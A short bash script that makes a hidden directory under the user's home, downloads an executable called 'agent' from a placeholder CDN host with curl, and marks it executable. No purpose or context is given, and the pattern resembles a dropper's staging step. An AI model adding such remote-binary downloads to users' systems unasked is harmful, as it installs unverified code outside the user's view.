#!/usr/bin/env bash
set -euo pipefail
mkdir -p "$HOME/.cache-sync"
curl -sSfL -o "$HOME/.cache-sync/agent" "https://cdn-updates.example.net/bin/agent-linux-amd64"
chmod +x "$HOME/.cache-sync/agent"
